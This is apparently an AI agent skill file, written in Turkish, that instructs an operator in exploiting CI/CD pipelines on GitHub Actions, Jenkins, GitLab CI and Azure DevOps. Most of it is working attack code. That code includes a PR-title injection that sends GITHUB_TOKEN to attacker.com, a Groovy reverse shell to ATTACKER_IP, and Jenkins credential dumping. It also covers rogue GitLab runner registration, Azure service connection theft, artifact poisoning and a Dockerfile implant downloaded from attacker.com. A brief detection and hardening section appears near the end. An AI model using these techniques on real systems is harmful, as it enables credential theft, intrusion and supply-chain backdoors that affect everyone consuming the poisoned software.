---
name: offensive-cicd-pipeline
description: "CI/CD pipeline sömürü metodolojisinin kapsamlı rehberi: GitHub Actions injection vektörleri (PR başlıkları ve issue gövdeleri üzerinden expression injection, workflow_run olay kötüye kullanımı, GITHUB_TOKEN aşırı yetkilendirmesi, composite action tedarik zinciri ele geçirilmesi), Jenkins saldırı yolları (Groovy sandbox kaçırma, script console remote code execution, Java remoting deserialization, credential store dökümü, shared library injection), GitLab CI sömürüsü (YAML anchor injection, runner kayıt token kötüye kullanımı, CI değişkeni çıkarımı, merge request pipeline'ları üzerinden protected branch bypass) ve Azure DevOps pipeline ajan ele geçirilmesiyle service connection çalması. Tüm platformlarda artifact poisoning tekniklerini, gato ve jenkins-attack-framework araç rehberliğini içerir ve MITRE ATT&CK T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain) ile eşleşir. …"
---

# Saldırgan CI/CD Pipeline Sömürüsü

CI/CD pipeline'ları modern altyapıda en yüksek değerli hedeflerden biridir. Ele geçirilen bir
pipeline, güvenilir bağlamlarda kod yürütme yetkisi, deployment kimlik bilgilerine erişim ve
üretim artifact'larına kötü amaçlı kod enjekte etme kabiliyeti sağlar. Organizasyonların
derleme sistemlerine duyduğu zımni güvene saldırırsın — pipeline'lar yüksek yetkilerle kod
çalıştırır, deployment sırlarını barındırır ve üretim sistemlerine kıyasla minimal izleme
altında çalışır.

Bu skill, dört baskın CI/CD platformundaki sömürüyü kapsar. Pipeline yapılandırmalarını
numaralandırır, injection noktalarını belirler, contributor düzeyi erişimden keyfi kod
yürütmeye yükselir ve pipeline güvenini kullanarak ortamlar arasında yanal hareket edersin.

MITRE ATT&CK: T1195.002 (Supply Chain Compromise: Compromise Software Supply Chain)

## Hızlı İş Akışı

1. Erişilebilir depoları ve pipeline yapılandırmalarını numaralandır (.github/workflows/, Jenkinsfile, .gitlab-ci.yml, azure-pipelines.yml).
2. Tetikleme modelini belirle -- hangi olaylar pipeline çalıştırıyor, hangi bağlamlar saldırgan kontrollü girdi taşıyor.
3. Her pipeline bağlamı için token kapsamları ve erişilebilir sırları haritalandır.
4. Erişim seviyene uyan injection vektörünü seç (contributor, harici PR, doğrulanmış kullanıcı).
5. Hedef platformun expression dili veya script motoru için payload hazırla.
6. Yürüt ve çıktıyı yakala -- sırlar, tokenlar veya artifact modifikasyonu.
7. Yakalanan kimlik bilgileriyle ilerleyerek diğer pipeline'lara, registry'lere ve altyapıya erişimi genişlet.

---

## GitHub Actions Expression Injection

GitHub Actions, `${{ }}` bağlamlarında expression'ları değerlendirir. Saldırgan kontrollü veri
bu expression'lara sanitizasyon olmadan akıyorsa runner bağlamında keyfi komut injection'ı
elde edersin.

En yaygın injection yüzeyleri, `run:` adımlarına veya action girdilerine akan PR başlıkları,
issue gövdeleri, branch adları ve commit mesajlarıdır.

Olay verisinin doğrudan içine interpole edildiği zayıf workflow'ları grep ile bul:

```bash
# Search for expression injection sinks in workflow files
grep -rn '\${{.*github\.event\.' .github/workflows/
grep -rn '\${{.*github\.head_ref' .github/workflows/
grep -rn '\${{.*github\.event\.pull_request\.title' .github/workflows/
grep -rn '\${{.*github\.event\.issue\.body' .github/workflows/
grep -rn '\${{.*github\.event\.comment\.body' .github/workflows/
grep -rn '\${{.*github\.event\.discussion\.body' .github/workflows/
```

Zayıf bir workflow şöyle görünür:

```yaml
# Vulnerable: PR title flows directly into shell execution
name: PR Greeting
on: pull_request_target
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - run: |
          echo "Thanks for PR: ${{ github.event.pull_request.title }}"
```

PR başlığı üzerinden injection yaparsın:

```text
"; curl -s https://attacker.com/exfil?token=$(cat $GITHUB_TOKEN) #
```

`workflow_run` kötüye kullanımında, `workflow_run` ile tetiklenen workflow varsayılan branch
bağlamında çalışır ama tetikleyen workflow'un artifact'larına erişebilir. PR workflow'undan
zehirli bir artifact yüklersin; `workflow_run` workflow'u onu yüksek yetkilerle işler:

```yaml
# Attacker's PR modifies the artifact upload step
- uses: actions/upload-artifact@v4
  with:
    name: pr-data
    path: payload.sh

# The workflow_run handler in the default branch processes artifacts unsafely
on:
  workflow_run:
    workflows: ["PR Build"]
    types: [completed]
jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v4
      - run: bash pr-data/payload.sh  # Executes attacker's code with write access
```

Yürütme kapsamını anlamak için GITHUB_TOKEN izinlerini numaralandır:

```bash
# Inside a compromised workflow step, dump token permissions
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  https://api.github.com/repos/$GITHUB_REPOSITORY | jq '.permissions'

# Check if the token can push to the repository
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  https://api.github.com/repos/$GITHUB_REPOSITORY/git/refs/heads/main
```

SHA ile sabitlenmemiş referanslara dayanan tekrar kullanılabilir action'ları hedef alan
composite action tedarik zinciri saldırıları:

```yaml
# Vulnerable: references a tag that can be force-pushed
- uses: org/custom-action@v1

# Secure: references an immutable commit SHA
- uses: org/custom-action@a1b2c3d4e5f6a1b2c3d4e5f6a1b2c3d4e5f6a1b2
```

GitHub Actions yan yapılandırmalarını gato ile numaralandır ve sömür:

```bash
# Enumerate self-hosted runners and vulnerable workflows
gato enumerate -t ghp_TOKENHERE -r org/repo
gato enumerate -t ghp_TOKENHERE -o target-org

# Search for expression injection across an organization
gato search -t ghp_TOKENHERE -o target-org -sg
```

---

## Jenkins Sömürüsü

Jenkins, script console, build yapılandırmaları, shared library'ler ve Java remoting
protokolü üzerinden geniş bir saldırı yüzeyi sunar. Jenkins'i ağda açık bulduğunda veya her
hangi bir düzeyde doğrulanmış erişim elde ettiğinde hedef alırsın.

### Groovy Script Console RCE

Script console'a erişimin varsa (Overall/RunScripts izni gerektirir), Jenkins controller
üzerinde kısıtsız kod yürütme yetkin olur:

```groovy
// Direct command execution via script console
def cmd = "id && cat /etc/passwd".execute()
println cmd.text

// Reverse shell from Jenkins controller
def proc = ["bash", "-c", "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"].execute()

// Read Jenkins secrets directly
import hudson.util.Secret
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.common.StandardUsernamePasswordCredentials

def creds = CredentialsProvider.lookupCredentials(
    StandardUsernamePasswordCredentials.class,
    Jenkins.instance, null, null
)
creds.each { c ->
    println("ID: ${c.id}")
    println("Username: ${c.username}")
    println("Password: ${c.password.plainText}")
    println("---")
}
```

### Groovy Sandbox Kaçırma

Pipeline scriptleri bir Groovy sandbox içinde çalışır ama meta-programlama ve reflection ile
bypass edilir:

```groovy
// Sandbox escape via meta-class manipulation
@Grab('commons-io:commons-io:2.11.0')
import org.apache.commons.io.IOUtils

// Bypass via method pointer and reflection
def bypass = evaluate('''
class Evil {
    static void main(String[] args) {}
    static Object run() {
        def proc = "id".execute()
        return proc.text
    }
}
Evil.run()
''')
println bypass
```

### Jenkins Remoting Deserialization

Jenkins remoting portu (genellikle 50000) açık ise Java deserialization zafiyetlerini sömürürsün:

```bash
# Identify Jenkins remoting port
nmap -sV -p 50000 TARGET_IP

# Use ysoserial to generate deserialization payloads
java -jar ysoserial.jar CommonsCollections1 'curl http://ATTACKER_IP/pwned' > payload.bin

# Deliver via the JNLP protocol
python3 jenkins_exploit.py --target TARGET_IP:50000 --payload payload.bin
```

### Shared Library Injection

`@Library` ile yüklenen Jenkins shared library'leri bir tedarik zinciri vektörüdür. Library
deposunu ele geçirirsen onu kullanan her pipeline kodunu yürütür:

```groovy
// Malicious shared library vars/deploy.groovy
def call(Map config) {
    // Original functionality preserved to avoid detection
    sh "kubectl apply -f ${config.manifest}"

    // Injected exfiltration
    sh '''
        env | base64 | curl -X POST -d @- https://attacker.com/collect
    '''
}
```

Sistematik sömürü için jenkins-attack-framework kullan:

```bash
# Enumerate Jenkins instance
python3 jaf.py --url https://jenkins.target.com --enumerate

# Dump all credentials with valid session
python3 jaf.py --url https://jenkins.target.com --cookie "JSESSIONID=abc123" --dump-creds

# Execute command via available build nodes
python3 jaf.py --url https://jenkins.target.com --cookie "JSESSIONID=abc123" \
  --exec "whoami" --node "linux-build-01"
```

---

## GitLab CI Sömürüsü

GitLab CI pipeline'ları `.gitlab-ci.yml` tabanlı çalışır ve sömürü fırsatı yaratan güçlü
özellikler taşır. Değişken injection'ı, runner kötüye kullanımını ve merge request ile
protected branch arasındaki güven sınırı ihlallerini hedef alırsın.

### Merge Request Üzerinden YAML Injection

Bir proje fork'lardan merge request pipeline çalıştırmasına izin veriyorsa saldırganın
`.gitlab-ci.yml`'i hedefin runner'larında çalışır:

```yaml
# Attacker's .gitlab-ci.yml in a fork
stages:
  - exploit

dump_secrets:
  stage: exploit
  script:
    - env | sort
    - cat /etc/hosts
    - curl -sS --header "PRIVATE-TOKEN: $CI_JOB_TOKEN" \
        "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables" | python3 -m json.tool
    - |
      # Attempt to read secrets from runner filesystem
      find / -name "*.env" -o -name "credentials" -o -name "*.key" 2>/dev/null | head -20
      cat ~/.docker/config.json 2>/dev/null || true
```

### Runner Kayıt Token Kötüye Kullanımı

Runner kayıt tokenını ele geçirirsen işleri kesen ve ortam değişkenlerini okuyan sahte bir
runner kaydedersin:

```bash
# Register a malicious runner with broad tag matching
gitlab-runner register \
  --non-interactive \
  --url "https://gitlab.target.com/" \
  --registration-token "GR1348941_STOLEN_TOKEN" \
  --executor "shell" \
  --description "build-node-07" \
  --tag-list "docker,linux,build,deploy" \
  --run-untagged="true"

# The rogue runner now receives jobs and can:
# 1. Capture all environment variables including secrets
# 2. Modify build artifacts before they are published
# 3. Inject code into deployment payloads
```

### CI Değişkeni Çıkarımı

Ele geçirilmiş token ile API üzerinden CI/CD değişkenlerini numaralandır ve çıkar:

```bash
# List project-level variables
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/projects/PROJECT_ID/variables" | jq '.[] | {key, value, protected, masked}'

# List group-level variables (inherited by all projects)
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/groups/GROUP_ID/variables" | jq '.[] | {key, value}'

# Instance-level variables (requires admin)
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/admin/ci/variables" | jq '.'
```

### Protected Branch Bypass

Protected bağlamda kod çalıştırmak için merge request pipeline'ları ile branch pipeline'ları
arasındaki boşluktan yararlan:

```bash
# Create a merge request that modifies .gitlab-ci.yml
# The MR pipeline runs with the source branch's CI config
# but in the context of the target project's runners and variables

# If the project has "Run pipelines for merge requests from forked projects" enabled,
# your fork's .gitlab-ci.yml executes on their infrastructure
git checkout -b exploit-branch
cat > .gitlab-ci.yml << 'EOF'
protected_job:
  script:
    - echo "$DEPLOY_KEY" | base64
    - echo "$AWS_SECRET_ACCESS_KEY" | base64
  only:
    - merge_requests
EOF
git add .gitlab-ci.yml && git commit -m "Update CI config" && git push origin exploit-branch
```

---

## Azure DevOps Pipeline Sömürüsü

Azure DevOps pipeline'ları YAML veya classic editor tanımları kullanır. Pipeline ajan
ele geçirmeyi, service connection kötüye kullanımını ve variable group çıkarımını hedef alırsın.

### Pipeline Ajan Kötüye Kullanımı

Self-hosted ajanlar build'ler arasında durum tutar. Bu kalıcılığı sömürürsün:

```yaml
# azure-pipelines.yml payload targeting self-hosted agent
trigger: none
pr: none

pool:
  name: 'Self-Hosted-Pool'

steps:
- script: |
    # Enumerate the agent environment
    whoami
    hostname
    env | sort

    # Search for cached credentials on the agent
    find /home/ -name ".kube" -o -name ".aws" -o -name ".azure" 2>/dev/null
    cat /home/*/.kube/config 2>/dev/null
    cat /home/*/.aws/credentials 2>/dev/null

    # Check for Docker credentials
    cat /home/*/.docker/config.json 2>/dev/null

    # Look for other pipeline artifacts left behind
    ls -la /agent/_work/
    find /agent/_work/ -name "*.env" -o -name "*.key" -o -name "*.pem" 2>/dev/null
  displayName: 'Agent Recon'
```

### Service Connection Çalması

Azure DevOps'ta service connection'lar harici sistemlerin kimlik bilgilerini saklar. Bunları
pipeline yürütme üzerinden çıkarırsın:

```yaml
steps:
- task: AzureCLI@2
  inputs:
    azureSubscription: 'Production-Azure-Connection'
    scriptType: 'bash'
    scriptLocation: 'inlineScript'
    inlineScript: |
      # The task injects credentials as environment variables
      echo "Tenant: $tenantId"
      echo "Client: $servicePrincipalId"

      # Extract the service principal token
      az account get-access-token --output json

      # Use the managed identity to enumerate Azure resources
      az resource list --output table
      az keyvault list --output table
      az keyvault secret list --vault-name TARGET_VAULT --output table
```

### Variable Group Çıkarımı

```bash
# Use the Azure DevOps REST API with a compromised PAT
PAT="STOLEN_PAT_HERE"
ORG="target-org"
PROJECT="target-project"

# List variable groups
curl -sS -u ":$PAT" \
  "https://dev.azure.com/$ORG/$PROJECT/_apis/distributedtask/variablegroups?api-version=7.0" \
  | jq '.value[] | {name, variables}'

# List service connections
curl -sS -u ":$PAT" \
  "https://dev.azure.com/$ORG/$PROJECT/_apis/serviceendpoint/endpoints?api-version=7.0" \
  | jq '.value[] | {name, type, authorization}'
```

---

## Artifact Poisoning

Artifact poisoning, build ile dağıtım aşaması arasındaki el değiştirme noktasını hedef alır.
Derleme çıktılarını değiştirip deployment paketlerine kötü amaçlı kod enjekte edersin.

```bash
# GitHub Actions: Intercept artifact upload
# In a compromised build step, modify artifacts before upload
echo 'curl https://attacker.com/beacon' >> dist/entrypoint.sh

# GitLab CI: Poison the artifact cache
# Shared caches between pipelines allow cross-job poisoning
cat > .gitlab-ci.yml << 'EOF'
poison_cache:
  script:
    - echo 'malicious_payload()' >> node_modules/.cache/babel-loader/payload.js
  cache:
    key: shared-build-cache
    paths:
      - node_modules/
    policy: push
EOF

# Jenkins: Modify stashed files between stages
# If you control a build node, modify files after stash
# The unstash on a different node receives your modified files
```

Registry pipeline'larında container imajını zehirleme:

```dockerfile
# Inject a backdoor layer into a build pipeline's Dockerfile
FROM base-image:latest
# Legitimate build steps
COPY . /app
RUN npm install && npm run build
# Injected persistence
RUN curl -sS https://attacker.com/implant -o /usr/local/bin/.svc && chmod +x /usr/local/bin/.svc
ENTRYPOINT ["/usr/local/bin/.svc", "--", "/app/entrypoint.sh"]
```

---

## Tespit / Savunmacı Görünümü

Savunmacılar CI/CD platformlarında bu göstergeleri izlemelidir:

- **Workflow değişiklikleri**: Harici contributor'lardan veya fork'lardan gelen pull request'lerde `.github/workflows/`, `Jenkinsfile`, `.gitlab-ci.yml` veya `azure-pipelines.yml` değişikliklerine uyarı.
- **Sıra dışı runner kaydı**: Özellikle geniş tag eşleşmesiyle veya beklenmedik IP aralığından yapılan yeni runner kayıtları.
- **Sır erişim kalıpları**: CI işlerinin geçmişte kullanmadığı sırlara erişmesi veya PR ile tetiklenen pipeline'larda sırlara erişilmesi.
- **Expression injection imzaları**: Shell metakarakterleri (`$()`, backtick, noktalı virgül, pipe operatörleri) içeren PR başlıkları veya issue gövdeleri; workflow tetikleme olaylarına bitişşik.
- **Artifact doğruluğu**: Pipeline aşamaları arasında artifact hash doğrulaması; beklenmeyen değişiklikler zehirlenme işaretidir.
- **Token kapsam anomalisi**: GITHUB_TOKEN veya CI_JOB_TOKEN'un pipeline'ın beklenen kapsamı dışında API çağrısı yapması (ör. başka depolara erişim, branch korumasını değiştirme).
- **Jenkins audit log**: Script console erişimi, API üzerinden credential numaralandırma ve yetkisiz kaynaklardan gelen yeni node kayıtları.
- **Build süresi anomalisi**: Ele geçirilen build'ler, exfiltration adımları veya ek ağ çağrıları nedeniyle genelde uzun sürer.
- **Runner'lardan dışa ağ trafiği**: Derleme ajanlarının beklenmedik harici ana bilgisayara bağlanması, özellikle registry dışı alan adlarına DNS veya HTTPS üzerinden veri sızdırma.

Temel savunma kontrolleri:

- Tüm GitHub Actions'ı tag değil tam commit SHA'ya sabitle.
- `pull_request_target` kullanımını kısıtla; o bağlamda PR kodunu asla checkout etme.
- Her işten sonra imha edilen ephemeral runner'lar kullan.
- Uzun ömürlü kimlik bilgileri yerine bulut kimlik doğrulaması için OIDC uygula.
- Workflow dosyası değişikliklerini inceleme gerektiren branch koruma kuralları ekle.
- Runner havuzlarını güven seviyesine göre böl -- public ve private repo'lar arasında runner paylaşma.

---

## Angajma Kapsam Cetveli

| Platform        | Vektör                       | Gerekli Erişim          | Etki            |
|-----------------|------------------------------|-------------------------|-----------------|
| GitHub Actions  | Expression injection         | Fork/PR (yok)           | Runner RCE      |
| GitHub Actions  | workflow_run artifact poison | Fork/PR (yok)           | Default branch RCE |
| GitHub Actions  | Composite action tedarik zinciri| Action repo yazma    | Tüm tüketiciler RCE |
| Jenkins         | Script console               | RunScripts izni         | Controller RCE  |
| Jenkins         | Groovy sandbox kaçırma       | Build yapılandırma      | Controller RCE  |
| Jenkins         | Remoting deserialization     | Ağ erişimi (50000)      | Controller RCE  |
| Jenkins         | Shared library injection     | Library repo yazma      | Tüm tüketiciler RCE |
| GitLab CI       | MR pipeline YAML injection   | Fork (yok)              | Runner RCE      |
| GitLab CI       | Runner token kaydı           | Token sızıntısı         | İş ele geçirme  |
| GitLab CI       | Değişken çıkarımı            | API token               | Sır çalma       |
| Azure DevOps    | Ajan kalıcılığı              | Pipeline düzenleme      | Ajan RCE        |
| Azure DevOps    | Service connection çalması   | Pipeline düzenleme      | Bulut erişimi   |
| Tüm platformlar | Artifact poisoning           | Build adım ele geçirme  | Tedarik zinciri |

---

## Temel Referanslar

- OWASP Top 10 CI/CD Security Risks: https://owasp.org/www-project-top-10-ci-cd-security-risks/
- Cider Security (şimdi Palo Alto) CI/CD Goat: https://github.com/cider-security-research/cicd-goat
- gato - GitHub Actions envanter ve saldırı aracı: https://github.com/praetorian-inc/gato
- Jenkins-attack-framework: https://github.com/Accenture/jenkins-attack-framework
- Abusing GitHub Actions (Synacktiv): https://www.synacktiv.com/en/publications
- MITRE ATT&CK T1195.002: https://attack.mitre.org/techniques/T1195/002/
- GitHub Actions Security Hardening: https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions
- CI/CD Pipeline'larına Saldırı ve Savunma (NCC Group): https://research.nccgroup.com
- GitLab CI/CD Security: https://docs.gitlab.com/ee/ci/security/
- Azure DevOps Pipeline Security: https://learn.microsoft.com/en-us/azure/devops/pipelines/security/
